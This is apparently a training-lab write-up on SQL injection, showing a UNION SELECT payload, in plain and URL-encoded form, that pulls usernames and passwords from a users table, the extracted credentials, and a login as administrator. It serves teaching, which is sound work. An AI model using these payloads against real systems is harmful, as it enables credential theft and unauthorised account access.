
## Retrieving Data with UNION SELECT

Once we have identified the number of columns and their data types, we can execute a UNION SELECT attack to retrieve sensitive data from the database.

### Laboratory Context

- The original query returns two columns, both with string data type
- The injection point is a quoted string within the WHERE clause
- The database contains the `users` table with `username` and `password` columns

### Example Payload

```sql
' UNION SELECT username, password FROM users--
```

## Laboratory

**Objective:** Retrieve all usernames and passwords from the `users` table.

**Procedure:**

1. Use the UNION SELECT payload:
   ```
   '+UNION+SELECT+username,password+FROM+users--
   ```

2. Retrieved data:
   ```
   wiener | p3gdiq29a4gl4mj8q97e
   administrator | h1i9lcrhi6o9634cwv7w
   carlos | 52a8s749z4sk6ur33uur
   ```

3. To solve the laboratory, log in with the administrator account using the password found: `h1i9lcrhi6o9634cwv7w`